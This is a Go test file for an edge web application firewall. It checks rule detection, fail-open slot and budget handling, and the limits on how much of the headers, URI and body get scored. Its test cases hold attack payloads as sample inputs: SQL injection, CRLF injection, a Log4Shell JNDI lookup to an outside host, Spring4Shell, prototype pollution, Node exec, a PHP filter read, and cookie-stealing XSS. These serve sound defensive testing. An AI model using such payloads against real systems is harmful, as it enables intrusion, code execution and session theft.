package edgewaf

import (
	"fmt"
	"net/http"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/onebox-faas/faas/pkg/api"
	"github.com/onebox-faas/faas/pkg/gateway"
)

func TestCheckInline(t *testing.T) {
	i := New(&recordingObserver{}, nil)
	for _, tc := range []struct {
		name     string
		s        gateway.WAFSample
		want     string
		wantRule int
	}{
		{name: "scanner user agent", s: withUA(sample(http.MethodGet, "/api/items?id=1", nil, ""), "sqlmap/1.7.2#stable (https://sqlmap.org)"),
			want: gateway.WAFInlineDetected, wantRule: 913100},
		{name: "CRLF injection in query", s: sample(http.MethodGet, "/login?next=%0d%0aSet-Cookie:%20session=attacker", nil, ""),
			want: gateway.WAFInlineDetected, wantRule: 921160},
		{name: "SQLi in query", s: sample(http.MethodGet, "/api/items?q=1%27%20OR%201%3D1--", nil, ""),
			want: gateway.WAFInlineDetected, wantRule: 942100},
		{name: "benign request", s: sample(http.MethodGet, "/api/orders?page=2&sort=created", nil, ""),
			want: gateway.WAFInlineClean},
		// Families amendment 21 added to the in-path set; block rules passed
		// all of these before.
		{name: "Log4Shell in User-Agent", s: withUA(sample(http.MethodGet, "/", nil, ""), "${jndi:ldap://203.0.113.7/a}"),
			want: gateway.WAFInlineDetected, wantRule: 944150},
		{name: "Spring4Shell class loader", s: sample(http.MethodGet, "/?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x", nil, ""),
			want: gateway.WAFInlineDetected, wantRule: 944130},
		{name: "prototype pollution", s: sample(http.MethodGet, "/?__proto__[admin]=1", nil, ""),
			want: gateway.WAFInlineDetected, wantRule: 934130},
		{name: "Node.js child_process", s: sample(http.MethodGet, "/?x=require('child_process').exec('id')", nil, ""),
			want: gateway.WAFInlineDetected, wantRule: 934100},
		{name: "PHP filter wrapper", s: sample(http.MethodGet, "/?f=php://filter/convert.base64-encode/resource=index.php", nil, ""),
			want: gateway.WAFInlineDetected, wantRule: 933140},
		{name: "TRACE method", s: sample(http.MethodTrace, "/", nil, ""),
			want: gateway.WAFInlineDetected, wantRule: 911100},
		// The platform policy applies in-path too: REST methods are allowed.
		{name: "DELETE is allowed", s: sample(http.MethodDelete, "/api/orders/7", nil, ""),
			want: gateway.WAFInlineClean},
		// Under strict inspection the body prefix is scored in-path
		// (amendment 22).
		{name: "XSS in JSON body", s: sample(http.MethodPost, "/api/comments", nil, `{"text":"<script>alert(document.cookie)</script>"}`),
			want: gateway.WAFInlineDetected, wantRule: 941100},
		{name: "SQLi in JSON body", s: sample(http.MethodPost, "/api/items", nil, `{"q":"1' OR 1=1-- "}`),
			want: gateway.WAFInlineDetected},
		{name: "benign JSON body", s: sample(http.MethodPost, "/api/orders", nil, `{"sku":"A-100","qty":2,"note":"leave at the door"}`),
			want: gateway.WAFInlineClean},
		// Without edge_waf_inline_body the gateway sends the headers of a
		// body but no bytes; body access must not turn that into a parse
		// failure.
		{name: "JSON headers without body bytes", s: withoutBody(sample(http.MethodPost, "/api/orders", nil, `{"q":"1' OR 1=1--"}`)),
			want: gateway.WAFInlineClean},
	} {
		t.Run(tc.name, func(t *testing.T) {
			res := i.CheckInline(tc.s)
			if res.Outcome != tc.want {
				t.Fatalf("outcome = %s (rules %v), want %s", res.Outcome, res.RuleIDs, tc.want)
			}
			if tc.wantRule != 0 && !slices.Contains(res.RuleIDs, tc.wantRule) {
				t.Errorf("rules = %v, want %d", res.RuleIDs, tc.wantRule)
			}
			if res.Seconds <= 0 {
				t.Errorf("seconds = %v, want the measured check time", res.Seconds)
			}
		})
	}
}

func TestCheckInlineFailsOpen(t *testing.T) {
	attack := withUA(sample(http.MethodGet, "/", nil, ""), "sqlmap/1.7.2")

	t.Run("no free slot", func(t *testing.T) {
		i := New(&recordingObserver{}, nil)
		fillInlineSlots(i)
		start := time.Now()
		res := i.CheckInline(attack)
		if res.Outcome != gateway.WAFInlineSkipped || res.SkipReason != gateway.WAFInlineSkipBusy {
			t.Fatalf("outcome = %s (%s), want skipped (busy)", res.Outcome, res.SkipReason)
		}
		// It waited for a slot before giving up (amendment 12).
		if waited := time.Since(start); waited < api.EdgeWAFInlineSlotWait {
			t.Errorf("skipped after %v, want at least the %v slot wait", waited, api.EdgeWAFInlineSlotWait)
		}
		// The skipped check is refunded to the app's budget.
		if b := i.inlineBudgets.m[attack.AppID].balance; b != api.EdgeWAFInlineMsPerAppBurst {
			t.Errorf("balance = %.1f, want the full burst back", b)
		}
	})

	t.Run("app budget exhausted", func(t *testing.T) {
		i, _ := newClockedInspector(&recordingObserver{})
		for i.admitInline(attack.AppID, "", estimateInline(0)) {
		}
		if res := i.CheckInline(attack); res.Outcome != gateway.WAFInlineSkipped || res.SkipReason != gateway.WAFInlineSkipBudget {
			t.Fatalf("outcome = %s (%s), want skipped (budget)", res.Outcome, res.SkipReason)
		}
		other := attack
		other.AppID = "app-2"
		if res := i.CheckInline(other); res.Outcome != gateway.WAFInlineDetected {
			t.Errorf("another app's check = %s, want detected (budgets are per app)", res.Outcome)
		}
	})
}

// adr: 831 amendment 16 — one account's flood across its apps holds every
// check slot, yet another account's check is served the next freed slot
// ahead of the flood's own waiting checks, instead of failing open as busy.
func TestCheckInlineAccountShare(t *testing.T) {
	flood := withUA(sample(http.MethodGet, "/", nil, ""), "sqlmap/1.7.2")
	flood.AccountID = "acct-flood"
	other := flood
	other.AccountID, other.AppID = "acct-other", "app-other"
	i := New(&recordingObserver{}, nil)
	if _, err := i.inlineWAF(true); err != nil {
		t.Fatal(err)
	}
	// Alone, the account takes every slot: the pool is work-conserving.
	for n := range i.InlineSlots() {
		if ok, _ := i.inlineSlots.acquire(flood.AccountID, 0); !ok {
			t.Fatalf("slot %d of %d refused to the only account using the pool", n+1, i.InlineSlots())
		}
	}
	// Its next check waits behind the full pool and is skipped as over its
	// share, not as a node capacity shortfall.
	if res := i.CheckInline(flood); res.Outcome != gateway.WAFInlineSkipped || res.SkipReason != gateway.WAFInlineSkipAccountShare {
		t.Fatalf("flood check on a full pool = %s (%s), want skipped (account_share)", res.Outcome, res.SkipReason)
	}

	// Both checks below are granted a slot, so the wait never runs out in a
	// passing test; a 1 s wait expired on a loaded race runner and the
	// flood's check left the queue before the slot was freed.
	i.inlineWait = time.Minute
	floodRes, otherRes := make(chan gateway.WAFInlineResult, 1), make(chan gateway.WAFInlineResult, 1)
	go func() { floodRes <- i.CheckInline(flood) }()
	waitForWaiters(t, i.inlineSlots, 0, 1)
	go func() { otherRes <- i.CheckInline(other) }()
	waitForWaiters(t, i.inlineSlots, 1, 1)

	// The freed slot goes to the other account although the flood's check
	// queued first; the flood's check gets the slot the other one frees.
	i.inlineSlots.release(flood.AccountID)
	waitForWaiters(t, i.inlineSlots, 0, 1)
	if res := <-otherRes; res.Outcome != gateway.WAFInlineDetected {
		t.Fatalf("the other account's check = %s (%s), want detected on the first freed slot", res.Outcome, res.SkipReason)
	}
	if res := <-floodRes; res.Outcome != gateway.WAFInlineDetected {
		t.Fatalf("the flood's waiting check = %s (%s), want detected on the next freed slot", res.Outcome, res.SkipReason)
	}
}

// fillInlineSlots takes every free check slot for a tenant no sample uses.
func fillInlineSlots(i *Inspector) {
	for {
		if ok, _ := i.inlineSlots.acquire("test-filler", 0); !ok {
			return
		}
	}
}

// waitForWaiters waits until the pool has the given within-share and
// over-share waiters queued.
func waitForWaiters(t *testing.T, p *slotPool, within, over int) {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for {
		p.mu.Lock()
		w, o := len(p.within), len(p.over)
		p.mu.Unlock()
		if w == within && o == over {
			return
		}
		if time.Now().After(deadline) {
			t.Fatalf("waiters = %d within, %d over; want %d, %d", w, o, within, over)
		}
		time.Sleep(time.Millisecond)
	}
}

func withUA(s gateway.WAFSample, ua string) gateway.WAFSample {
	s.Header = s.Header.Clone()
	s.Header.Set("User-Agent", ua)
	return s
}

// adr: 831 amendment 12 — a check that finds every slot busy waits for one
// instead of failing open at once, and its seconds include the wait.
func TestCheckInlineWaitsForASlot(t *testing.T) {
	attack := withUA(sample(http.MethodGet, "/", nil, ""), "sqlmap/1.7.2")
	i := New(&recordingObserver{}, nil)
	if _, err := i.inlineWAF(true); err != nil {
		t.Fatal(err)
	}
	// A generous wait keeps the test independent of scheduler latency.
	i.inlineWait = time.Second
	fillInlineSlots(i)
	const hold = 20 * time.Millisecond
	go func() {
		time.Sleep(hold)
		i.inlineSlots.release("test-filler")
	}()
	res := i.CheckInline(attack)
	if res.Outcome != gateway.WAFInlineDetected {
		t.Fatalf("outcome = %s (%s), want detected once a slot freed", res.Outcome, res.SkipReason)
	}
	if res.Seconds < hold.Seconds() {
		t.Errorf("seconds = %v, want the wait for the slot (%v) included", res.Seconds, hold)
	}
	// The app is charged the check, not the wait.
	if spent := api.EdgeWAFInlineMsPerAppBurst - i.inlineBudgets.m[attack.AppID].balance; spent >= float64(hold/time.Millisecond) {
		t.Errorf("budget charged %.1f ms, want the check's time without the %v wait", spent, hold)
	}

	i.inlineWait = 0
	fillInlineSlots(i)
	start := time.Now()
	if res := i.CheckInline(attack); res.SkipReason != gateway.WAFInlineSkipBusy || time.Since(start) > hold {
		t.Errorf("no wait: %s (%s) after %v, want an immediate busy skip", res.Outcome, res.SkipReason, time.Since(start))
	}
}

// adr: 831 — amendment 18: a page on another host of a shared apps domain can
// plant a cookie in a visitor's browser, so a detection that comes only from
// request cookies is marked; the gateway still blocks it but boxes nobody.
func TestCheckInlineMarksCookieOnlyDetections(t *testing.T) {
	i := New(&recordingObserver{}, nil)
	planted := func(s gateway.WAFSample) gateway.WAFSample {
		s.Header.Set("Cookie", "theme=dark; promo=1' OR '1'='1' --")
		return s
	}
	for _, tc := range []struct {
		name        string
		s           gateway.WAFSample
		cookiesOnly bool
	}{
		{name: "attack only in a cookie", s: planted(sample(http.MethodGet, "/api/orders?page=2", nil, "")), cookiesOnly: true},
		{name: "attack only in the query", s: sample(http.MethodGet, "/api/items?q=1%27%20OR%201%3D1--", nil, "")},
		{name: "attack in a cookie and the query", s: planted(sample(http.MethodGet, "/api/items?q=1%27%20OR%201%3D1--", nil, ""))},
	} {
		t.Run(tc.name, func(t *testing.T) {
			res := i.CheckInline(tc.s)
			if res.Outcome != gateway.WAFInlineDetected {
				t.Fatalf("outcome = %s, want detected", res.Outcome)
			}
			if res.CookiesOnly != tc.cookiesOnly {
				t.Fatalf("CookiesOnly = %v, want %v (rules %v)", res.CookiesOnly, tc.cookiesOnly, res.RuleIDs)
			}
		})
	}
}

// adr: 831 — amendment 19: a check scores at most a bounded amount of header
// bytes, so one client's large headers cannot hold a check slot for long.
func TestBoundHeaders(t *testing.T) {
	small := http.Header{"User-Agent": {"Mozilla/5.0"}, "Accept": {"*/*"}}
	if got := boundHeaders(small); len(got) != 2 || got.Get("User-Agent") != "Mozilla/5.0" {
		t.Fatalf("headers within the bounds changed: %v", got)
	}
	long := http.Header{"Cookie": {strings.Repeat("x", 3*api.EdgeWAFMaxInspectHeaderValueBytes)}, "User-Agent": {"sqlmap/1.7"}}
	got := boundHeaders(long)
	if n := len(got.Get("Cookie")); n != api.EdgeWAFMaxInspectHeaderValueBytes {
		t.Fatalf("long value scored %d bytes, want %d", n, api.EdgeWAFMaxInspectHeaderValueBytes)
	}
	if got.Get("User-Agent") != "sqlmap/1.7" {
		t.Fatal("a short header next to a long one was dropped")
	}
	many := http.Header{}
	for i := range 64 {
		many.Set(fmt.Sprintf("X-Pad-%02d", i), strings.Repeat("y", 1024))
	}
	total := 0
	for name, values := range boundHeaders(many) {
		for _, v := range values {
			total += len(name) + len(v)
		}
	}
	if total > api.EdgeWAFMaxInspectHeaderBytes || total < api.EdgeWAFMaxInspectHeaderBytes/2 {
		t.Fatalf("scored %d header bytes, want close to but at most %d", total, api.EdgeWAFMaxInspectHeaderBytes)
	}
	// A cut value never ends inside a multi-byte character.
	utf := http.Header{"X-Name": {strings.Repeat("é", api.EdgeWAFMaxInspectHeaderValueBytes)}}
	if v := boundHeaders(utf).Get("X-Name"); !utf8.ValidString(v) {
		t.Fatal("a cut value is not valid UTF-8")
	}
}

// TestCheckInlineWithoutStrictInspection: an account
// edge_waf_strict_inspection leaves out keeps the baseline in-path set, so
// a rule already in block refuses nothing new, but a check still scores only
// the URI's first 8 KiB (ADR-831 amendment 21).
func TestCheckInlineWithoutStrictInspection(t *testing.T) {
	i := New(&recordingObserver{}, nil)
	baseline := func(s gateway.WAFSample) gateway.WAFSample { s.Strict = false; return s }
	for name, s := range map[string]gateway.WAFSample{
		"TRACE method":         sample(http.MethodTrace, "/", nil, ""),
		"PHP filter wrapper":   sample(http.MethodGet, "/?f=php://filter/convert.base64-encode/resource=index.php", nil, ""),
		"a URI past the bound": sample(http.MethodGet, "/search?q="+strings.Repeat("a", 2*api.EdgeWAFMaxInspectURIBytes), nil, ""),
		// The baseline set never reads the body (amendment 22 is strict only).
		"attack only in body": sample(http.MethodPost, "/api/comments", nil, `{"text":"<script>alert(document.cookie)</script>"}`),
	} {
		if res := i.CheckInline(baseline(s)); res.Outcome != gateway.WAFInlineClean {
			t.Errorf("%s: outcome = %s (rules %v, categories %v), want clean on the baseline set", name, res.Outcome, res.RuleIDs, res.Categories)
		}
	}
	// The baseline set still blocks what it always did, also within the
	// scored prefix of a long URI.
	sqli := sample(http.MethodGet, "/api/items?q=1%27%20OR%201%3D1--&pad="+strings.Repeat("a", 2*api.EdgeWAFMaxInspectURIBytes), nil, "")
	if res := i.CheckInline(baseline(sqli)); res.Outcome != gateway.WAFInlineDetected || res.Oversized {
		t.Errorf("SQLi before the cut: outcome = %s oversized = %v, want a scored detection", res.Outcome, res.Oversized)
	}
}

// TestSampledCheckReportsUninspectedURI: a sampled check scores the URI's
// prefix and reports the URI as uninspected, as warn and block treat it, so
// observe does not silently miss a payload past the cut (ADR-831 amendment
// 21).
func TestSampledCheckReportsUninspectedURI(t *testing.T) {
	waf, _ := sharedInspector(t).engine(1)
	uri := "/search?pad=" + strings.Repeat("a", api.EdgeWAFMaxInspectURIBytes) + "&q=1%27%20UNION%20SELECT%20password%20FROM%20users--"
	res, err := evaluate(waf, sample(http.MethodGet, uri, nil, ""))
	if err != nil {
		t.Fatal(err)
	}
	if !res.Detected || !res.Oversized || !slices.Contains(res.Categories, api.EdgeWAFCategoryUninspectedURI) {
		t.Fatalf("result = %+v, want an uninspected-uri detection", res)
	}
	short, err := evaluate(waf, sample(http.MethodGet, "/search?q=shoes", nil, ""))
	if err != nil || short.Detected || short.Oversized {
		t.Fatalf("short URI = %+v (%v), want clean", short, err)
	}
}

// TestCheckInlineChargesBodyUpFront: a check with a body reserves budget for
// its fields before it runs, so a burst of body checks cannot admit far more
// work than the app's balance (ADR-831 amendment 22).
func TestCheckInlineChargesBodyUpFront(t *testing.T) {
	if full, bare := estimateInline(api.EdgeWAFMaxInlineBodyBytes), estimateInline(0); full < 10*bare {
		t.Fatalf("estimate for a 2 KiB body = %.1f ms, header-only %.1f ms; want the body to dominate", full, bare)
	}
	i := New(&recordingObserver{}, nil)
	body := `{"a":"` + strings.Repeat("x", api.EdgeWAFMaxInlineBodyBytes) + `"}`
	if !i.admitInline("app-1", "", estimateInline(len(body))) {
		t.Fatal("first body check refused")
	}
	admitted := 1
	for ; admitted < 1000 && i.admitInline("app-1", "", estimateInline(len(body))); admitted++ {
	}
	if burst := int(api.EdgeWAFInlineMsPerAppBurst / estimateInline(api.EdgeWAFMaxInlineBodyBytes)); admitted > burst+1 {
		t.Errorf("admitted %d body checks before settling, want at most about %d", admitted, burst+1)
	}
}

func withoutBody(s gateway.WAFSample) gateway.WAFSample {
	s.Body = nil
	return s
}

// TestCheckInlineBoundsBody: a strict in-path check scores at most
// api.EdgeWAFMaxInlineBodyBytes of the body (ADR-831 amendment 22). An attack
// in a cut-off prefix is still found; one past the cut is left to the
// sampled check.
func TestCheckInlineBoundsBody(t *testing.T) {
	i := New(&recordingObserver{}, nil)
	pad := strings.Repeat("a", 4*api.EdgeWAFMaxInlineBodyBytes)
	attack := `<script>alert(document.cookie)</script>`
	for _, tc := range []struct {
		name string
		body string
		want string
	}{
		{name: "attack before the cut of a long body", body: `{"text":"` + attack + `","pad":"` + pad + `"}`, want: gateway.WAFInlineDetected},
		{name: "attack past the cut", body: `{"pad":"` + pad + `","text":"` + attack + `"}`, want: gateway.WAFInlineClean},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if res := i.CheckInline(sample(http.MethodPost, "/api/comments", nil, tc.body)); res.Outcome != tc.want {
				t.Fatalf("outcome = %s (rules %v), want %s", res.Outcome, res.RuleIDs, tc.want)
			}
		})
	}
}

// TestBoundURI: a sampled check scores at most api.EdgeWAFMaxInspectURIBytes
// of the URI, so its cost stays bounded (ADR-831 amendment 21).
func TestBoundURI(t *testing.T) {
	if got := boundURI("/a?b=c"); got != "/a?b=c" {
		t.Fatalf("a short URI changed: %q", got)
	}
	long := "/q?x=" + strings.Repeat("é", api.EdgeWAFMaxInspectURIBytes)
	got := boundURI(long)
	if len(got) > api.EdgeWAFMaxInspectURIBytes || len(got) < api.EdgeWAFMaxInspectURIBytes-4 {
		t.Fatalf("scored %d URI bytes, want close to but at most %d", len(got), api.EdgeWAFMaxInspectURIBytes)
	}
	if !utf8.ValidString(got) {
		t.Fatal("a cut URI is not valid UTF-8")
	}
	// A cut never splits a %XX escape.
	for _, pad := range []int{1, 2} {
		esc := strings.Repeat("a", api.EdgeWAFMaxInspectURIBytes-pad) + "%41" + strings.Repeat("b", 10)
		if got := boundURI(esc); strings.Contains(got, "%") || len(got) != api.EdgeWAFMaxInspectURIBytes-pad {
			t.Fatalf("cut %d bytes into an escape: kept %d bytes ending %q", pad, len(got), got[len(got)-3:])
		}
	}
	// Bytes are scored as sent: a NUL is not rewritten.
	raw := "/q?x=%00\x00" + strings.Repeat("a", api.EdgeWAFMaxInspectURIBytes)
	if got := boundURI(raw); !strings.HasPrefix(got, "/q?x=%00\x00") || len(got) != api.EdgeWAFMaxInspectURIBytes {
		t.Fatalf("a cut URI changed its bytes: %q...", got[:12])
	}
}
